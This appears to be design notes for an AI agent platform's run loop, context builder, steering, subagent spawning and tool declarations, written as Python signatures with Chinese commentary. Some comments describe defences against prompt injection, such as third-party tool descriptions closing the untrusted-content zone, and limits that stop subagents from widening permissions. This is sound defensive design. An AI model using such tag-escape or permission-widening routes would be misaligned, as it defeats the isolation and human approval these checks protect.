class ScriptedModelClient:   # 离线 provider，让 loop/SSE/权限/HITL 全无可网可测
    # 第 n 轮答第 n 次调用；脚本耗尽是 `ScriptExhaustedError`，不是"模型说完了"
    # ScriptedTurn: events（末位 Stop）| error+fail_after（含 0=未产事件即断）| hang_after（ stall 等外部 cancel）
    # requests / pending_turns / queue() 供断言与中途补轮；delay_s 走可注入时钟

# app/agent/context.py —— T4.3 落地的装配面（一个 run 构造一次，持有该 run 的快照）
class ContextBuilder:
    def __init__(self, snapshot, *, tools=(), skills=(), persona=None,
                 thread: ThreadParams = ..., environment: EnvironmentInfo | None = None,
                 clock=None): ...
    def build(self, history: Sequence[ModelMessage] = ()) -> BuiltContext
    # 可寻址读面：system_prompt / sections / tools / params / config_version / notes
class BuiltContext:   # 只读派生物：不含 user/thread/run 身份（不变量#1）
    request: ModelRequest; params: ResolvedParams; sections: tuple[ContextSection, ...]
    estimated_{system,history,tool}_tokens   # 相加 = estimated_input_tokens（水位输入）
    unanswered_tool_calls; stray_tool_calls; notes: tuple[str, ...]
    def params_summary() -> dict   # §6 run.params_json 的内容（含 config_version/max_turns）

def render_history(rows) -> HistoryRender   # message_part 行 → 模型消息；dropped 只记 code
# build() 收 Sequence[ModelMessage] 或 HistoryRender；传后者才把丢行原因并进 notes
# （否则"写侧坏了"与"用户取消了"在 run.params_json 里长得一模一样）
def wrap_untrusted(source, content, status=None) -> str    # §8.5；content 里出现本 tag 会被中和
def estimate_tokens(text) -> int             # chars/4；只用于水位，预算按 provider usage

# 三条归属决定（实现已钉死，改动等于改契约）：
# · 取料：system prompt = persona + 环境 + 权限模式 + tool catalog 摘要 + skills 索引 +
#   agents 索引 + untrusted 声明七段（agents 段是 T10.2 新加的：`task` 的参数是一个名字，
#   名字没有索引可查就等于让模型猜——与 skills 同一套渐进披露）。tools 由 T6.1 投影后传入、
#   skills 由 T9.2 的 SkillIndex 传入、agents 由 T10.1 的 AgentIndex 传入，
#   persona 是**代码常量**（voice ≠ capability，走代码评审；T10.1 把 agents 正文放进快照，
#   T10.2 的派生路径经 persona= 把它换成子 run 自己的正文——替换的是注入点，不是常量身份）。
#   两个索引段的成立条件都是**本次请求的 catalog 里真有那个工具**（`skill_load` / `task`）：
#   T10.2 的子集会收窄工具面，promise 一个不存在的工具 = 每轮一次 tool-not-found。
#   本模块零 I/O（AST 守卫），故同快照渲染逐字节一致、宿主事实不进 prompt。
#   catalog/index 里**别人写的文本**（MCP tools/list 的 description、插件 skill frontmatter）走
#   `_data_line`：取首行 + 截断 + 中和本 tag —— 否则第三方能在"可信的那半"里关掉 §8.5 的隔离区，
#   且无需改配置或 reload。
# · mode 的读者（T8.4 起是**三个**）：引擎、系统提示词、装配的出生值，全部经
#   permissions/thread_modes.resolve_thread_mode —— 一个内存覆盖 + 一个行值，两处各判一次就会
#   让 prompt 描述一档、引擎执行另一档（modes.py 的契约就是"MODE_NOTES 每句话都为真"）。
# · 拒 vs 滤：model 不在 allowed_models、permission_mode 不在 allowed_modes（含被移除的
#   plan 与被禁的 bypass）⇒ ContextError(code=…) 拒 —— 不换模型、不改用户的审批姿态；
#   被关掉的 tool/skill ⇒ 消失 + note（只会让 run 变弱）。
# · 三态 scalar：thread 覆盖 ?? settings.provider；provider 侧写 null = **不发该参数**
#   （ProviderConfig.temperature/top_p 可空，T4.3 与 ADR-001 同步）。

# app/agent/loop.py —— T4.4 落地的主循环（纯函数 + 全量依赖注入 ⇒ 无可网可测）
async def run_turns(deps: LoopDeps, *, identity: RunTarget,
                    history: Sequence[ModelMessage] = ()) -> LoopResult
# LoopDeps = 三个 repo(runs/messages/usage) + context(T4.3) + model(T4.1) +
#            events(EventSink) + tools(可空；接缝类型见 `app/tools/base.py`，实现是
#            T6.2 的 ToolDispatcher，接上它的是 T6.8) + cancel(可空；缺省读 run.cancel_requested) + clock
#            + steers(可空；T8.6 的引导队列接缝，缺省"这一 run 不收引导"，实现在 app/agent/steering.py)
# LoopResult = {status, error_code, turns, message_ids, final_text, total_tokens, notes}
#   —— 除"接线错误"（run 不存在 / run 行与快照不一致）外一律**返回不抛出**：模型失败是运行结果，
#      不是 HTTP 异常；我们的 bug 则先落终态再**重新抛出**（traceback 必须存活，§12 排障前提）
# EventSink.emit(EventType, payload)：seq/cursor 与 §8.6 redaction 归 sink（T5.1），loop 不自造序号
# EventType（app/agent/events.py；信封仍归 T5.1）= §4 那些点分值，**发布后不改名**，值集由守卫用例钉住；
#   加值是被允许的（T8.6 加了 `message.steered` ⇒ 27 个），但守卫注释要求同时到位：消费它的
#   前端 reducer 用例 + architecture §6.2 的表 + 本清单。T10.3 没有加值——`subagent.started/finished`
#   自 M5 就在清单里——而是让它们**第一次真的有生产者**（父的 recorder），并把它们的 payload 收进
#   `SubagentStartedPayload`/`SubagentFinishedPayload` ⇒ 进 `gen_typescript` 的 WIRE 名单，前端 reducer
#   的 `DelegationStatus` 直接取自生成的类型（三件套的"前端用例"那一半在 `web/src/lib/reduce.test.ts`）。

# 错误分类表（模块 docstring 是权威副本，每行都有用例）：
#   completed | provider_error | model_stream_error | empty_response | response_truncated |
#   content_filtered | max_turns_exceeded | wall_clock_exceeded | ContextError.code |
#   internal_error(且重新抛出) | cancelled
# 状态机（定稿）：6 态两集 —— RUN_ACTIVE{pending,running,awaiting_input} /
#   RUN_TERMINAL{completed,failed,cancelled}；**没有 `cancelling`**，取消 = `cancel_requested` 位
#   （`status` 与它组成的二元组严格比合并成单值更有表达力）。0001 的 CHECK 与这两个集合**必须相等**，
#   由 test_db_migrate 的结构守卫钉住（解析 DDL 的值集 == repo 集合；插入 `cancelling` 被拒）。
# 终态是吸收态且由 repo 强制：同态重入 no-op，从终态改向任何其他状态（含回到 active）抛
#   ConflictError —— run 行必须是记录，不能被崩溃兜底或一个 bug 改写。
# 终态写盘之后的一切（params 审计快照、终态事件、aborted 收尾）都是 best-effort：行一旦终态
#   就不再被改写，投递失败只记日志。
# 取消的两张脸都收敛在此：/cancel 置位 → 每 turn 边界轮询；`task.cancel()` → CancelledError
#   在流内抛出 → 终态写盘走 `asyncio.shield`，记为 cancelled 并**正常返回**（取消是意图不是崩溃）。
#   被取消的那一轮绝不落 assistant 行（不变量#3：取消永不伪装成 Stop）。
# 轮次预算来自**行本身**：`run.max_turns` 是创建时授予的额度，起点是 `run.turn_count`
#   （T8 恢复同一条 run 行）；与快照不一致时以行为准并记 note，不拒运行。
# `message.started` 之后必有收尾：失败/取消路径发 `message.completed{status:"aborted"}`（无
#   `message_id`，因为没有行）—— 前端不能留永不闭合的气泡，流上与重放必须一致。
# `stop=length` 在回答 tool_calls **之前**判（参数被截断 = 调用从未完成）。
# runner 的结果必须收敛：多余/重复的 call id 丢弃（留下即 stray tool 消息 ⇒ 该线程之后每个请求
#   都被 provider 拒），缺失的补一条诚实拒绝，两者都记 note。
# 历史修复（`repair_history`）把补的答案插在**开它的那条 assistant 之后**，不是队尾：
#   provider 要求 tool 消息紧跟开它的 turn，而 §7 的 steer 可能落在两者之间。
# 同一条理由的正面版（T8.6）：`regroup_tool_answers` 是 repair 的第 0 遍——把落在「开调用」与
#   「答调用」之间的 user 行推到答案之后。行序是写入时刻的事实（引导是在工具执行期间落库的），
#   而 turn 边界注入的在世 context 本来就是答案在前；不重排则 §7 的 steer 一用就造出一条
#   之后每次 run 都被 provider 拒收的历史 —— 且只有重启后才暴露。计数 note `regrouped_tool_answers:N`
#   与 `repaired_unanswered_calls:N` 分开：一个是顺序错，一个是行缺失，是两种事故。
# turn 边界的三个检查点次序（T8.6）：cancel → wall clock → steers → build。前两个是"这个 run
#   还可不可以再花一次请求"，答案是否时不该再读引导队列。
# assistant/tool 行的 payload 键与 T4.3 的渲染契约同源；`<untrusted>` 包裹两侧共用一个函数
#   ⇒ 在世轮次与重放历史逐字节相同（守卫用例）。T8.6 把这条推广到被引导过的历史：注入的文本走
#   `render_history` 同一个渲染器，且 `regroup_tool_answers` 使重放落在同一位置（用例逐字节比对）。

# app/agent/steering.py —— T8.6 落地的引导读面（写面在 RunAssembler.steer）
# 引导 = 一条 `message` 行：role='user'、run_id=当时活跃的 run、text part payload 带
#   {kind:'steer'}。因此它天然满足：跨重启不丢（重放历史时就带着它）、不需要新表/新列/迁移、
#   与 §7 的 client_msg_id 幂等共用同一唯一索引、且只有一处作者（行）。
# SteerQueue(messages, principal, run_id, watermark)：take() 取 seq > watermark 的 user 行，
#   按 seq 升序、每边界至多 STEERS_PER_BOUNDARY 条，并**推进** watermark（消费而非窥视——loop
#   的 context 在内存里，它自己无法表达"未读"）。watermark 的种法是关键：
#     · 新 run = 那条开局 user 行的 seq（否则 run 把自己的开场白当成引导再注入一次）；
#     · 续跑 run = 刚渲染进 context 的最大行 seq（崩溃前落的引导已经在历史里了，从 0 起会二注入）。
# 边界读到的行**不在此写回**：run 行/事件流是 loop 的单写面，而"读到第几行"是活 task 的内存事实，
#   持久化它就需要新列，换来的只是把 `message.steered` 事件换个地方再写一遍。
# 续跑的另一半（T8.6）：崩溃前落的引导由 render_history 带进重建 context，watermark 压在它上面 ⇒
#   队列永不报告它 ⇒ 面板会对模型已收到的消息永远显示"排队中"。故 `ResumePoint.adopted_steers`
#   携带这些行，loop 在第一个边界**只报告不追加**（同一帧、同一 note）。
# 两个数（原则而非记忆）：MAX_STEER_CHARS 4000（引导是一句校正，不是第二份任务书 —— 开一轮的
#   MAX_CONTENT_CHARS 仍是 100k，被拒时 use_instead 指名那条路）；MAX_QUEUED_STEERS 8
#   （一个边界的注入量必须有界，否则未看的 run 会被自己的队列撑出上下文窗口；T13.2 压缩落地时随之复核）。
# 越界是拒绝不是挤掉：丢一条用户被告知已存的引导，比让用户等一下更坏。

# app/agent/runner.py —— T4.5 落地的监督面（loop 是"一次运行"，这里是持有者）
class RunManager:
    def __init__(self, runs: RunRepo, *, events: RunEventBus | None = None): ...
    async def start(spec: RunSpec) -> RunHandle      # 同 run_id 二次 start ⇒ ConflictError
    async def cancel(principal, run_id, *, interrupt=True) -> CancelOutcome
    async def drain(*, grace_s=5.0, interrupt=True) -> DrainReport     # 机制，非策略
    async def reclaim_dangling(*, error_code="process_restarted") -> ReclaimReport
    def live_count(user_id=None) -> int              # T13.4 的门禁从这里取数
# RunSpec = identity + LoopDeps + history —— 由建 run 行的调用方装配（T5.2），
#   snapshot 在它构造时就被 ContextBuilder 抓住 ⇒ 本层永不读配置。
# 四条口径（实现已钉死）：
#   · **单写者**：一条 run 行在本进程只有一个 live task；registry 槽位在第一个
#     await **之前**同步占住，所以并发 start 不可能都通过。
#   · **cancel = 耐久位 + 进程内 token + 立即 task.cancel()**（用户选定）：位先写，
#     因为"没有被监督的悬挂 pending 行"也要留下事实；token 与调用方的 CancelCheck
#     **组合而非替换**（绕过 manager 直接写位的调用方仍要在下个边界被看到）。
#     `interrupt=False` 是协作模式，且 `interrupted` 只报告"真的打断了"。
#   · **崩溃是兜底不是改写**：先读行 —— 已终态就一个字都不动（吸收态），
#     `report.status/error_code` 一律取**行的值**而非报告者的判断；写不进（DB 死了）
#     ⇒ 记日志 + `status=None` + 留给下次开机的回收，绝不让异常变成 asyncio 噪音
#     （endpoint 返回 202 且不 await run task，重抛等于没人认领的证据）。
#     CancelledError 例外：它必须继续传播，drain 靠它区分被打断的 run。
#   · **重启回收覆盖全部三个 active 态**（含 `awaiting_input`，用户选定）：M4 无法区分
#     "可恢复的等待"与"被抛弃的等待"，而永远 awaiting_input 的行比 failed 更坏。
#     T8.1 的收窄已落地：`reclaim_active` 返回 `(reclaimed, kept)`——有 pending
#     interrupt 的 awaiting_input 行保留，其余照旧落 failed；`reclaim_dangling`
#     先经 `InterruptRepo.expire_overdue` 把超时已过的 pending 落 expired 再回收
#     （保留必须有界；keep 的判定住在 SQL 里，没接 sweeper 的构造也会 keep）。
#     回收是**一条事务的 compare-and-set**（`RunRepo.reclaim_active`：UPDATE 自带
#     status IN RUN_ACTIVE，被抢先终态的行既不改也不返回），本进程在跑的 run 按 id 排除。
#     它与 `expire_overdue` 一样是全仓没有 principal 的库写（先例
#     `AuditRepo.record(principal=None)`），因此**不可从 `app/api/**` 到达**
#     （守卫用例按路径豁免定义者）；事件按各行**自己的 user** 追加。
# 终态事件由注入的 `RunEventBus`（协议，run-addressable；实现是 `agent/sse.py` 的
#   `EventHub`，T5.1 顶掉了原先只落库的 `EventLogBus`——协议不变 ⇒ 本模块的发布点
#   一行未改）发出，只在**本层真的写了行**时发 —— 重复的 run.failed 是矛盾不是确认。
#   supervisor 不知道有没有开着的 message 气泡，也不去猜（读事件尾巴是把顺序事实放错
#   层）：规则归 reducer（T5.4 `web/lib/reduce.ts`）——
#   **终态 run 事件若没有配对的 message.completed，那个气泡就是 aborted**。
#   T5.1 交付的是让这条规则站得住的前提，而不是规则本身：见下一条。

# app/agent/sse.py —— T5.1 落地的流门面（ADR-002 的读侧）
# EventHub = thread 级 fan-out + `RunEventBus` + 读侧；RunRecorder = 一条 run 的
#   `loop.EventSink`（同一条写路径，两处接缝）；编码层 = §7 的 `id:`/`event:`/`data:`。
# 五条口径（实现已钉死）：
#   · **hub 送的是唤醒，不是事件**：写者提交后 signal，读者按自己的 cursor 从
#     `event_log` 读 ⇒ 每一帧都先是一行已提交的库记录（live ⊆ durable 是结构事实），
#     慢客户端没有 per-client 缓冲因而无从丢弃、无从阻塞（T5.1"不阻塞 run"的诚实版本），
#     而 live 与 replay 是同一个循环 —— "流上与重放必须一致"不是一句要记得守的话。
#   · **delta 批量，shape 事件立刻落库**：`text/thinking/args` delta 走 T2.3 的批量，
#     其余（message.*、tool_call.*、终态）一律当场 flush —— 否则断线重连可能拿到
#     `run.cancelled` 排在其取消的那段文本之前，进程死了还会把缓冲里的正文丢在原地。
#   · **supervisor 写的终态经由该 run 的 recorder 落库**（若 recorder 还在）：让 run
#     自己攒下的 delta 先写、终态最后写；recorder 不在（开机回收）就走一次性 recorder ⇒
#     **两个写面是同一条装配**（同一处 redaction / 时钟 / 批量 / 释放规则），外部发布的事件
#     不会与 loop 自己写的事件长成两种形状。补气泡的是看见全部事件的那一层，不是报丧的那一层。
#   · **流的结束条件取自生产者的事件序，不取自计时器**：`run.finished` 即止；
#     failed/cancelled 之后 §7 的 `error` 才是最后一帧（两个生产者都这么发），
#     在终态帧就掐断会把原因从线上切掉；连接建立时 run 已终态 ⇒ 读完即止，不空挂。
#     但**「行已终态」单独是太早的证据**（两个生产者都先落行再发帧，loop 是刻意为之：客户端
#     见帧回读 `GET /runs/{id}` 必须看到一致的行）⇒ 判据是本层的 recorder 注册表：writer 活着
#     就在册，写过终态即注销。
#   · **`EventHub.close()` 先 flush 在册 recorder 再关流**（尽力而为，失败只记日志）：关流是最后
#     一个保证还能写库的时刻，缓冲里那段答复丢了就再也重放不出来。关停顺序见 §11 —— drain 策略
#     归 T13.5，故今天被 shutdown 打断的 run 仍是下次开机的回收对象，区别是它的记录不再缺尾。

# app/agent/assembly.py —— T5.2a 落地的装配层（全仓唯一一处「建 run 行 → RunSpec → start」的顺序；
#   T10.2 起有两个入口、一份配方：`submit()` 派生用户开的 run，`app/agent/spawn.py` 派生模型用
#   `task` 开的 run —— 后者**回调**本层的公开件（`run_tools`/`child_context`/`retire_run`/
#   `close_out`/`release_with_run`）而不是重写那段顺序，两份配方漂移的地方正是"这次调用有没有被记账"）
# ProviderClients = 按配置代际**引用计数**持有 ModelClient（factory 可注入 ⇒ 测试用
#   ScriptedModelClient）。不变量#6 要 run 持出生时的快照，而 provider 凭据就在快照里 ⇒
#   client 属于代际而非进程；归零才 aclose，于是「reload 不中断在跑的 run」（ADR-011）是
#   结构事实而不是「改 key 要重启」的例外。lease 挂在 RunHandle.task 的 done-callback 上，
#   与 runner 自己的孤儿兜底 finalizer 同一种形状（回调里只调度，不 await）。
# RunAssembler.submit(principal, thread_id, content, client_msg_id, attachments)
#   → SubmittedRun{message, run, handle, lease}；顺序即契约：
#   ① 同 thread 已有 active run ⇒ ConflictError（409）：两个 run 写一条 thread 的历史就是
#     竞态；运行中追加引导是 §7 的 `/steer`（M8），不是第二个 run。与 T13.4 的
#     `max_concurrent_runs` 不重叠 —— 那是 per-user 配额，这是 per-thread 语义。
#     这个判据是 check-then-act，所以它需要仲裁者：**per-thread 内存锁**（`_ThreadGate`，
#     覆盖 ①→⑧ 全程；ADR-014 单节点下是完备的，且并发不重叠时零成本）。
#     刻意**不用**"每 thread 至多一条 active run"的部分唯一索引：T10.2 的子 run 与父 run
#     同 thread 并存，那是计划已选的架构 —— "一次一条"是本入口的规则，不是 schema 的事实。
#     （落地补充：`active_for` 因此多了一个 `root_only` 读法给 `/steer` 与 thread 详情用，
#     而本入口的闸仍看全部 active 行 —— 子 run 同样是这条 thread 历史的写者。）
#   ② `MessageRepo.append(client_msg_id=…)` 回 `created=False` ⇒ 幂等重放：直接回既有
#     run_id，不建新行也不起新 task；仲裁者是唯一索引 `idx_message_client_msg`，不是
#     读-后-写（那个窗口挡不住双击）。
#   ③ run 行的 `model`/`config_version` 取自**同一快照**的 `ContextBuilder.params` ——
#     loop 的 `_require_consistent` 会拒不一致 ⇒「行与快照同代」必须在这里就成立。
#   ④ `start()` 失败（NotFound/Conflict）不能让行停在 pending：立刻 stamp `failed` 并发
#     `error` 事件（客户端不该盯着一个永不动的气泡），recorder `aclose()`、lease 释放 ——
#     失败与成功共用同一处收尾。
# 值策略（空白/超长）归本层而非请求 schema：`content` ≤ `MAX_CONTENT_CHARS`、
#   `client_msg_id` 去空白后 ≤ `MAX_CLIENT_MSG_ID_CHARS`（空白串视同没有 —— 它会让库层
#   抛 ValueError 变成 500）。分工一句话：**形状不对 → 框架 422 `validation_failed`；
#   形状对但本 build 拒做 → 400 `invalid_request`（带 `field`/`max`/`given`）**。
#   放在装配层是因为这是每个调用方（含将来的 CLI/T8 恢复）共用的缝。
# 竞速输家退掉自己的行之后，还要把 `thread.last_run_id` 指回赢家：建行那一步已经把指针
#   挪到输家身上了，不改的话详情视图会与 202 的响应互相打脸（尽力而为，改不动只记日志）。
# 历史 = `MessageRepo.list`（该 thread 全部行）→ `render_history` → `build(render)`
#   （dropped 的 code 进 notes）。T6.1 的 tools 投影与 T9.2 的 SkillIndex 在此之前一律传空
#   ⇒ M5 的 run 无工具；`EnvironmentInfo` 用缺省（沙箱事实属 T6.x）。
# `build_context(snapshot, model=…, temperature=…, permission_mode=…)` 是**唯一**把 thread 意图对快照
#   求值的入口：`POST /threads`（T5.2b）与 `submit()` 共用它，`ContextError`（刻意是 ValueError，
#   `core.errors` 是封闭注册表）→ `InvalidRequestError` + `details.context_code` 的翻译也只做一次。
# T5.2b 顺带落下三处库读：`RunRepo.active_for`（per-thread 闸，谓词与开机回收共用 `RUN_ACTIVE`，
#   tie-break 到 `id`）、`MessageRepo.find_by_client_msg_id`（幂等快路，仲裁仍是 `append` 事务内的去重
#   与 `idx_message_client_msg` 唯一索引）、`EventLogRepo.run_events`（§7 的 run 局 `after_seq` 分页，
#   T2.3 当初显式让给 API owner）。
# T10.2 给这三个读面各加一条**子代理分支**（都不改既有调用方的默认语义）：`active_for(root_only=)`
#   给 `/steer` 与 thread 详情的 `active_run`——用户引导的是"他正在对话的那个 run"，子 run 没有引导
#   队列（写了行就没人读，面板会永远显示"排队中"）；`submit` 的闸仍看全部 active 行（子 run 同样是
#   本 thread 历史的一个写者，答案本来就是"不许再开一条"）；`MessageRepo.list(root_runs_only=)` 给
#   `_history`——喂给模型的历史只含用户自己开的 run，而 `GET /threads/{id}/messages` 仍返回全部行
#   （行是记录，历史是 per-run 的，正是不变量#1 的两半）。`RunRepo.create` 带 `parent_run_id` 时
#   **不再挪 `thread.last_run_id`**（只 bump `updated_at`）：那个指针的意思是"这个对话的这一轮"，
#   子代理是这一轮内部的一步。

# app/agent/spawn.py —— T10.2 落地的派生面（`task` 的实现半；声明半在 tools/builtin/task.py）
class SubagentSpawner:   # 每 run 一个，由 `RunAssembler.run_tools` 构造 ⇒ 计数器就是活子 run 数
    async def run(*, ctx, agent, prompt) -> TaskReport   # 实现 tools/builtin/task.py 的 TaskChannel
@dataclass(frozen=True)
class TaskReport: status ∈ {completed, failed, cancelled, timeout, refused, unavailable} + run_id/text/code/turns/tokens
# 分工一句话：**assembly 是"一条 run 如何诞生"的唯一作者，spawn 是"一次委托意味着什么"的唯一作者**。
#   派生复用 assembly 的三个公开件（`child_context` / `run_tools` / `release_with_run`+`retire_run`
#   +`close_out`），不重写建 run 的顺序；`app/agent` 仍不许 import `app.subagents.defs`（文件与栅栏），
#   但**可以** import `app.subagents.index`（`resolve_agent` 是纯函数：T10.1 就是为"派生路径与 dump 不能
#   各说一套"而写的那个唯一作者），守卫因此按包分工重画。
# · **一切出自父的出生快照**：`ctx.snapshot.agents.get(name)` + `resolve_agent`（不读盘、不读 live 代际，
#   不变量#6 下移一层）；子的 `run` 行拿 `parent_run_id`/`agent_name`/解析后的 `max_turns`/`config_version`
#   （不再对 `settings.limits` 取 min——那是第二个 clamp 作者）。
# · **子面 ⊆ 父面是结构事实**：子的 registry 由**父 registry 的 bindings**过滤后重建（`ToolRegistry.build`
#   仍是限额与门控的唯一作者），所以"声明不能加宽"不靠检查而靠形状。三种声明三种答案：`tools` 省略 =
#   继承**并减去 `task`**（默认不嵌套，这才让 depth 上限成为"没人正常会碰到"的界）；`tools: []` = 一个都
#   不要；显式列表 = 定义在**申请**自己的面（写了 `task` 才允许再派生），`exclude_tools` 最后减（护栏压过
#   白名单，因为两个文件打架时窄的那个不会造成伤害）。
# · **三个预算，三个作者**：`MAX_SPAWN_DEPTH`=2（按 `run.parent_run_id` 链**走行**得出层级，不信任自己
#   写过的 params——那个值会被子 loop 的终态审计覆写；走读有界，环路读作"太深"）、`MAX_CHILDREN_PER_RUN`=4
#   （每父 run 在飞子数；check 与占位在同一个 await-free 段里，否则一次并发派生能双双通过）、墙钟 =
#   `min(agent timeout_s, 父 run 的剩余预算)`（子不得比它的父活得久，否则 `limits.wall_clock_s` 就从"一条 run"
#   退化成"一个 agent"）。刻意**不设**进程级子 run 总数：那是配额，而配额已经有作者（T13.4 的
#   `max_concurrent_runs`，本片交给它一个明确问题：`RunManager.live_count` 今天把子 run 也算进去）。
# · **子只回答，不对话（T10.3 改写了半句）**：历史 = 只带那一段 brief（`tool_call.args_json` 就是它的持久位置，因为 prompt 是
#   模型写的而不是用户写的）；`steers=None`；**questions/plans 仍不接线** ⇒ 子的 `ask_user` 走 M7 的
#   fail-closed 终局拒绝（子的通道是人就是它回给父的那份报告；plans 是 `ThreadModeStore.set_mode`
#   的唯一授权写者，不接它才让"子不能改这条会话的审批姿态"成为结构事实）。
#   **approvals 自 T10.3 起接上**：子的 `ask` park 在真 interrupt 行上，由同一用户在同一个 thread 回答
#   （§9 那行"父级弹窗审批"），但 `run_tools(..., subagent=True)` 让 `ToolDispatcher` 以
#   `remembered_approvals=False` 调通道 ⇒ prompt 行不带 `grant_pattern`、只 offered `once`。原因：
#   session grant 的 key 是 (user, thread, 代次)，为一次委托点的"记住"会放宽父 run 与该会话之后每个
#   run——"子被批时悄悄改写父"因此在**写入处**不可表示，`PermissionApprovals.answer` 那条既有拒绝只是兜底。
#   子的 gate 与 prompt **仍读同一个 `ThreadModeStore`**（key 是 (user, thread, 代次)）：共享它是
#   "会话切进 `plan` 不能靠派生绕过地板"的唯一保证；而生效档与声明值的关系见下面 forward.py 一节
#   （T10.3 定死：**线程的 live override 覆盖定义的声明**，定义的 `permission_mode` 是起始姿态不是地板，
#   地板仍只有操作者那一份 —— `allowed_modes` / `policy.disallow_bypass` / plan 的 write/exec 拒绝）。
# · **等的形状**：`RunHandle.wait(timeout=…)`（不是 `asyncio.timeout` 套 `gather`：读者放弃不得杀死被等的
#   run）⇒ `task` 声明 `self_bounded`，dispatcher 不再套 `tools.yaml` 的每次调用超时；截止是"子自己的
#   budget"，而那个数在任何 config 文件里都表达不出来。超时/取消两条路都会 `runner.cancel(child)`：
#   取消到达时把子一起带走是本 handler 的自洁（T10.2 就做的那半），一个没人读答案的子 run 是纯粹的
#   浪费；超时后还等一次子的终态，为的是把它已写下的最后一段文本带回报告。
#   T10.3 补上另外两半：**人的注意力不算子的预算**（bound 到期时若子行 `awaiting_input` 且有 pending
#   等待，父改等那一行自己的 `timeout_at`，parked 的那段计进 `TaskReport.waited_ms` → tool 结果
#   `metadata["waited_ms"]` → `ToolOutcome.waited_ms`，即 M8 已有的那条退款通道），以及**耐久位的取消传播**
#   （子的 `LoopDeps.cancel` 沿 `run.parent_run_id` 链读位，≤ MAX_SPAWN_DEPTH 步，所以父被别的连接取消、
#   甚至父的 task 已不在，子仍会在自己的下一个边界停下）。
# · **回灌**：子的 final_text 成为父的一条 tool 结果，且**照常进 `<untrusted>`**（它不是装配期被评审过的
#   指令，而是一个读过不可信输入的模型的散文——豁免名单里加它就是 §8.5 的洞）。失败码只新增
#   `subagent_budget` 一个；其余按既有先例复用（未知名字=`args_invalid`、超时=`timeout`、其余=默认
#   `handler_error`），理由写在 `task.py` 的映射处。

# app/agent/forward.py —— T10.3 落地的"委托在子之外长什么样"（三条规则，三个读者）
# spawn 是"子怎么诞生"，本模块是子跑起来之后别人怎么看见它、以及父欠它多少时间：
# · **规则1 汇入（读侧，不复制）**：子的 recorder 出生即带 `source_run_id = 派生它的 run`，于是
#   `?run_id=父` 的流的过滤从 `run_id == bound` 变成 `joins_stream(event, bound)` =
#   `run_id == bound or source_run_id == bound`；**空串两侧都读作"无"**（否则一条忘了填字段的
#   行会汇入所有流）。生命周期判据是另一个谓词 `owns_stream`（= `run_id == bound`）：子在
#   `task` 调用内部到达自己的终态，父的流不能因此关闭。一行一帧、`seq` 各归各（重放与流同一条
#   路径 ⇒ "流上与重放必须一致"不需要第二处维护），depth-2 时孙只汇入子那条流，根经子的卡片再下钻
#   （把根 id 冗余到每行会是 `run.parent_run_id` 的第二作者）。
# · **规则2 边界（父写，成对出现）**：`subagent.started` / `subagent.finished` 由**父的 recorder**
#   写（不变量#1：只有父的 task 能往父的 seq 上追加），payload 是 `SubagentStartedPayload`
#   {run_id=子, agent, call_id, depth, max_turns, deadline_s} 与 `SubagentFinishedPayload`
#   {run_id, agent, status ∈ 四个结束态, code, turns, total_tokens, waited_ms}。
#   `refused`/`unavailable` 永不发帧（没建过 run，就没有要闭合的边界）。best-effort：帧写不进去
#   是 trace 缺一条边界，不是"一次失败的工具调用"。
# · **规则3 人不算子的预算**：`human_wait_bound(runs, interrupts, principal, run_id, clock)` →
#   "子正 park 在某行上时，那行还剩多少秒"，否则 `None`（不在等 / 已过 deadline / 无 interrupts 表
#   ⇒ 不可证的延长一律不给）。bound 取自行而不是常量：行的 deadline 不随 reload 变，且
#   `expire_overdue` 保证过期的 pending 一定消失 ⇒ 这里算出的延长永不会长过它数的那个问题。
# · **重启侧的两道锁（本模块的暂停规则依赖它们）**：`RunRepo.reclaim_active` 的 keep 谓词加
#   `parent_run_id IS NULL`（子的 park 不是可续跑的等待：它没有自己的会话，重建所需的 persona/收窄面/
#   brief 都随派生它的 task 一起没了），`reclaim_dangling` 随后
#   `InterruptRepo.cancel_pending_for_runs` 把那些行落 `cancelled`（终态 run 旁边的 pending 行
#   = 角标数着、对话框能答、没人会认领的卡）；`RunAssembler.resume` 对非根行回 `reason="subagent"`
#   （它重建的是**用户的** run：thread 行的 model/mode、整代际 registry、代码 persona、过滤掉子行的历史
#   ——拿它跑一个子会在错误的授权下花掉一次真请求，而每一列看起来都正常）。
#   于是父的 `task` 行按 T8.2 的 self_bounded 续跑规则重派 ⇒ 起一条**新**子，恢复面仍只有一个作者。

# app/tools/base.py —— T6.1 落地的声明面（§4 草图与落地形态的差异都写在这里）
@dataclass(frozen=True)
class ToolSpec:
    name: str                      # 全局唯一；mcp/plugin 用命名空间前缀
    description: str
    kind: ToolKind                 # StrEnum，值集 == tool_call.kind 的 CHECK（守卫用例）
    namespace: ToolNamespace       # 同上 == tool_call.namespace
    args_model: type[BaseModel] | None
    input_schema: Mapping          # 见下"单一真相"
    read_only: bool
    destructive: bool              # 与 read_only 互斥（构造即拒）
    concurrency_safe: bool         # True → 可与其他 safe 工具并行
    timeout_s: float | None        # 工具**自己的上限**（不是生效值）
    max_result_bytes: int | None   # 同上
    permission_target: Callable[[Mapping], str | None] | None   # 例: "git status"
    handler: ToolHandler | None    # None = 声明了但本 build 没实现 → 不进 catalog + warning
    def target_for(args) -> str | None: ...   # permission_target 的调用点

**三条落地裁定（改动等于改契约）：**
- **参数的单一真相按 namespace 分**：builtin 的 `input_schema` 由 `args_model` **派生**
  （`build_input_schema`：内联 `$ref`/`$defs`、丢 `title`、强制 `type:object` +
  `additionalProperties:false`、必须能 `json.dumps`），显式传 schema 直接拒——两处真相迟早
  打架（模型被告知 `limit` 是整数、host 却拒 `"10"`）。mcp/plugin 反过来：schema 是外部事实
  （ADR-007 的 `tools/list`），原样声明且**没有** `args_model`。外部 schema 只查地板
  （object 类型、`required ⊆ properties`、可序列化），组合子（`anyOf`/`oneOf`）原样转发——
  我们不是在重写别人的契约。
- **生效限额归 registry**：`ToolSpec.timeout_s/max_result_bytes` 是 ceiling，实际值
  `min(entry, defaults, ceiling, TOOL_*_HARD_MAX)` 落在 `ToolLimits`，`ToolContext.limits`
  传给 handler；工具自己的专属旋钮（`bash.hard_timeout_s`、`http_fetch.allowed_domains`）
  不进 `ToolLimits`，handler 从 `ctx.snapshot` 按名读 —— 否则每加一个配置旋钮都要改这个类型。
  `ToolLimits` 是 §4 没画的新类型，`ToolContext` 同理（identity + workspace + snapshot +
  clock + limits；`sandbox` 字段为 `object`：协议已在 T6.3 落地
  （`app/sandbox/base.py`），但 tools 层守卫禁止 `app.tools -> app.sandbox`，
  接缝保持结构化）。
